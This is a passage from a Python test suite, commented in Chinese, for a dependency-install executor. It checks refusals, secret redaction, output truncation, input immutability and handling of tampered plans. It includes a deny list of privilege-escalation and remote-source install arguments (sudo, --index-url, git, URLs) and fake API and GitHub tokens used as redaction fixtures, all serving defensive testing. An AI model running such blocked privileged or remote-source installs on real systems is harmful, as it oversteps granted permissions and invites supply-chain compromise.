# E20 无提权 / 无声明修改 / 无 git / 无网络来源
# ---------------------------------------------------------------------------

FORBIDDEN_TOKENS = ["sudo", "runas", "--user", "--target", "--prefix", "--root",
                    "--upgrade", "-U", "--force-reinstall", "-e", "--editable",
                    "--registry", "--index-url", "--extra-index-url", "--find-links",
                    "http://", "https://", "git", "-g", "--global", "--save",
                    "--legacy-peer-deps", "--force", "--no-save"]
DECL_BEFORE = open(os.path.join(PY_ROOT, "requirements.txt"), encoding="utf-8").read()


def _has_forbidden(argv, token):
    if token in ("http://", "https://"):
        return any(token in str(a) for a in argv)
    return any(str(a) == token or str(a).startswith(token + "=") for a in argv)


r20, s20 = _run(PY_PLAN, py_env())
r20n, s20n = _run(NODE_PLAN, node_env())
viol = [t for t in FORBIDDEN_TOKENS
        for argv, _ in list(s20.calls) + list(s20n.calls) if _has_forbidden(argv, t)]
check("E20a 所有 argv 不含提权/声明修改/git/网络来源/注册表类参数",
      not viol and s20.n == 2 and s20n.n == 2, f"违规={viol}")
check("E20b node argv 不含 install/publish/link/-g/--prefix/--registry",
      not any(_has_forbidden(s20n.argv(1), t) for t in
              ("install", "publish", "link", "-g", "--prefix", "--registry")))
check("E20c 结果中三个否定式承诺恒为 False；依赖声明文件未被改动",
      r20.privilege_escalated is False and r20.declarations_touched is False
      and r20.retried is False and r20n.privilege_escalated is False
      and r20n.declarations_touched is False
      and open(os.path.join(PY_ROOT, "requirements.txt"), encoding="utf-8").read() == DECL_BEFORE)
check("E20d network_used_by_package_manager 如实标注（执行时 True，拒绝时 False）",
      r20.network_used_by_package_manager is True
      and r12a.network_used_by_package_manager is False)

# ---------------------------------------------------------------------------
# E21 未声明依赖
# ---------------------------------------------------------------------------

r21a, s21a = _run(PY_PLAN, py_env(root=WRONG_PY))
NODE_UNDECL = make_node_project(declared="")
r21b, s21b = _run(NODE_PLAN, node_env(root=NODE_UNDECL))
check("E21 目标不在声明/锁文件中 → TARGET_NOT_DECLARED（python + node），零安装调用",
      r21a.failure_reason == "TARGET_NOT_DECLARED" and s21a.n == 0
      and r21b.failure_reason == "TARGET_NOT_DECLARED" and s21b.n == 0,
      f"{r21a.failure_reason}/{r21b.failure_reason}")

# ---------------------------------------------------------------------------
# E22 stdout / stderr 卫生
# ---------------------------------------------------------------------------

SECRET_OUT = "sk-live-abcdef0123456789SECRET999"
SECRET_ERR = "ghp_0123456789abcdefghijklmnopqrstuvwxyzZ"
LONG_OUT = ("\n".join(f"line-{i:03d} padding padding padding" for i in range(200))
            + f"\nTOKEN={SECRET_OUT}\n").encode("utf-8")
LONG_ERR = (f"PASSWORD={SECRET_ERR}\n" + "\n".join(f"e{i}" for i in range(120))).encode("utf-8")


def big(i, argv, kw):
    if "ci" in argv or "install" in argv:
        return _completed(argv, 0, LONG_OUT, LONG_ERR)
    return _completed(argv, 0)


r22, s22 = _run(PY_PLAN, py_env(), handler=big)
d22 = json.dumps(r22.to_dict(), ensure_ascii=False)
check("E22a 结果中不含任何原始 secret（stdout / stderr 两处注入均已脱敏）",
      SECRET_OUT not in d22 and SECRET_ERR not in d22 and r22.secret_redacted is True)
check("E22b 超长输出被截断（output_truncated=True）且尾部 ≤40 行 / ≤2 KiB",
      r22.output_truncated is True
      and len(r22.stdout_tail.splitlines()) <= MAX_TAIL_LINES
      and len(r22.stdout_tail.encode("utf-8")) <= MAX_TAIL_BYTES
      and len(r22.stderr_tail.splitlines()) <= MAX_TAIL_LINES
      and len(r22.stderr_tail.encode("utf-8")) <= MAX_TAIL_BYTES,
      f"lines={len(r22.stdout_tail.splitlines())} bytes={len(r22.stdout_tail.encode('utf-8'))}")
check("E22c 只落 digest（脱敏后）+ 全量 bytes 计数，不落原始全文",
      r22.stdout_digest and r22.stderr_digest
      and r22.stdout_bytes == len(LONG_OUT) and r22.stderr_bytes == len(LONG_ERR)
      and r22.stdout_digest != executor._sha1(LONG_OUT.decode("utf-8"))
      and r22.stderr_digest != executor._sha1(LONG_ERR.decode("utf-8"))
      and "line-000" not in (r22.stdout_tail or "")
      and "PASSWORD=" not in (r22.stderr_tail or ""),
      f"out={r22.stdout_bytes}/{len(LONG_OUT)} err={r22.stderr_bytes}/{len(LONG_ERR)}")

r22d, s22d = _run(PY_PLAN, py_env(), handler=ok_all(b"ok\n", b""))
check("E22d 小输出不截断，secret_redacted=False",
      r22d.output_truncated is False and r22d.secret_redacted is False
      and r22d.stdout_tail == "ok" and r22d.stdout_bytes == 3,
      f"{r22d.stdout_tail!r}/{r22d.stdout_bytes}")

# ---------------------------------------------------------------------------
# E23 输入不可变
# ---------------------------------------------------------------------------

v23 = copy.deepcopy(PY_VIEW)
env23 = py_env()
v23_snap = copy.deepcopy(v23)
env23_snap = copy.deepcopy(env23)
_run(v23, env23)
check("E23a dict 形态 plan 与 env 在调用前后逐字节一致",
      v23 == v23_snap and env23 == env23_snap)

p23 = O_PY.plan
p23_snap = p23.to_dict()
_run(p23, py_env())
check("E23b dataclass 形态 plan 在调用后 fields 未变",
      p23.to_dict() == p23_snap and p23.plan_id == PY_PLAN.plan_id)

env23b = node_env()
env23b_snap = copy.deepcopy(env23b)
_run(O_NODE.plan, env23b)
check("E23c 计划无法通过 env 写入（env 不被修改）", env23b == env23b_snap)

# ---------------------------------------------------------------------------
# E24 内部异常
# ---------------------------------------------------------------------------

def boom_on_install(i, argv, kw):
    if "ci" in argv or "install" in argv:
        raise RuntimeError("injected internal failure")
    return _completed(argv, 0)


r24, s24 = _run(PY_PLAN, py_env(), handler=boom_on_install)
check("E24 内部异常（spy 抛错）→ status=failed / EXECUTOR_INTERNAL_ERROR，不向外抛出",
      r24.status == "failed" and r24.failure_reason == "EXECUTOR_INTERNAL_ERROR"
      and r24.success is False, f"{r24.status}/{r24.failure_reason}")

def spawn_fails(i, argv, kw):
    if _is_install_call(argv):          # 探测正常，仅安装进程启动失败
        raise OSError("spawn failed")
    return _completed(argv, 0)


r24b, s24b = _run(PY_PLAN, py_env(), handler=spawn_fails)
check("E24b 进程启动失败（OSError）→ SPAWN_FAILED 且 side_effects_possible=False",
      r24b.status == "failed" and r24b.failure_reason == "SPAWN_FAILED"
      and r24b.side_effects_possible is False,
      f"{r24b.failure_reason}/{r24b.side_effects_possible}")

r24c, s24c = _run("not-a-plan", py_env())
check("E24c 完全不可读的输入不抛异常，返回 refused",
      r24c.status == "refused" and s24c.n == 0, f"{r24c.status}/{r24c.failure_reason}")

# ---------------------------------------------------------------------------
# E25 5G 交接
# ---------------------------------------------------------------------------

r25, s25 = _run(PY_PLAN, py_env())
check("E25a executed → verifier_handoff.required is True，kind/target 与计划一致",
      r25.verifier_handoff == {"kind": PY_VIEW["verification"]["kind"],
                               "target": PY_VIEW["verification"]["target"],
                               "required": True},
      f"{r25.verifier_handoff}")

r25b, s25b = _run(NODE_PLAN, node_env(), handler=install_result(3))
r25c, s25c = _run(NODE_PLAN, node_env(), handler=timeout_on_install)
check("E25b failed / timeout → required is False（仍记录交接信息）",
      r25b.verifier_handoff["required"] is False
      and r25c.verifier_handoff["required"] is False,
      f"{r25b.verifier_handoff}/{r25c.verifier_handoff}")

r25d, s25d = _run(forge(PY_VIEW, {"safety.ceiling": "INJECT"}), py_env())
check("E25c refused（可读计划）→ required is False；计划不可读 → handoff 为 None",
      r25d.verifier_handoff["required"] is False
      and _run(None, py_env())[0].verifier_handoff is None,
      f"{r25d.verifier_handoff}")

CONCLUSION_KEYS = {"verified", "verification_result", "repair_success", "fixed"}
check("E25d 结果不含任何'修复成功 / verified'结论字段（5F 只报执行结果）",
      not (set(r25.to_dict()) & CONCLUSION_KEYS)
      and not any(k in ("verified", "repair_success") for k in r25.to_dict()))

# ---------------------------------------------------------------------------
# E26 不越权执行（组合矩阵）+ 白名单封闭性
# ---------------------------------------------------------------------------

MATRIX = [
    ("合法计划", PY_PLAN, py_env(), True),
    ("node 合法计划", NODE_PLAN, node_env(), True),
    ("篡改 ceiling", forge(PY_VIEW, {"safety.ceiling": "INJECT"}), py_env(), False),
    ("篡改 plan_id", forge(PY_VIEW, {"decision_id": "dc-000000000000"}, recompute=False), py_env(), False),
    ("未知字段", forge(PY_VIEW, {"x": 1}), py_env(), False),
    ("未知 kind", acts(PY_VIEW, {**A_PY, "kind": "SHELL_EXEC"}), py_env(), False),
    ("多变更动作", acts(PY_VIEW, {**A_PY}, {**A_PY}), py_env(), False),
    ("未确认", PY_PLAN, py_env(confirmed=False), False),
    ("非法目标名", forge(PY_VIEW, {"target": {"ecosystem": "python", "name": "a b",
                                             "from_declaration": True}}), py_env(), False),
    ("非法 project_root", PY_PLAN, py_env(project_root="rel"), False),
    ("包管理器不可用", PY_PLAN, py_env(), False),
    ("未声明依赖", PY_PLAN, py_env(root=WRONG_PY), False),
    ("非 READY", build_plan(D_OK), py_env(), False),
]
ok26, bad26 = True, []
for label, plan, env, expect_exec in MATRIX:
    handler = (lambda i, a, k: _completed(a, 1)) if label == "包管理器不可用" else None
    r, s = _run(plan, env, handler=handler)
    good = (r.status == "executed") == expect_exec and s.n <= 2 and r.retried is False
    if not good:
        ok26 = False
        bad26.append(f"{label}: executed={r.status == 'executed'}/expect={expect_exec}/n={s.n}")
check("E26a 组合矩阵：status=='executed' ⟺ 全部闸门通过；每次调用 subprocess ≤2、retried 恒 False",
      ok26, "; ".join(bad26))

obs = [_run(p, e)[0] for _, p, e, _ in MATRIX]
obs_reasons = {r.failure_reason for r in obs if r.failure_reason}
check("E26b 所有 failure_reason 均在白名单内且 status 均在值域内",
      obs_reasons <= set(FAILURE_REASONS)
      and all(r.status in STATUSES for r in obs),
      f"越界={sorted(obs_reasons - set(FAILURE_REASONS))}")

def _is_frozen(obj, field):
    try:
        setattr(obj, field, "X")
        return False
    except Exception:
        return True


_r_frozen = _run(PY_PLAN, py_env())[0]
_base_keys = set(_r_frozen.to_dict())
check("E26c 结果对象为 frozen dataclass（不可篡改）且 to_dict 键集合稳定",
      _is_frozen(_r_frozen, "status") and _is_frozen(_r_frozen, "failure_reason")
      and all(set(r.to_dict()) == _base_keys for r in obs),
      f"键数={len(_base_keys)}")

# ---------------------------------------------------------------------------
# 清理
# ---------------------------------------------------------------------------

for link in JUNCTIONS:
    try:
        os.rmdir(link)          # junction 用 rmdir 摘除，避免 rmtree 递归进目标
    except OSError:
        pass
for d in TMPDIRS:
    shutil.rmtree(d, ignore_errors=True)

n_pass = sum(1 for _, c, _ in results if c)
print(f"\n===== {n_pass}/{len(results)} PASS =====")
sys.exit(0 if n_pass == len(results) else 1)
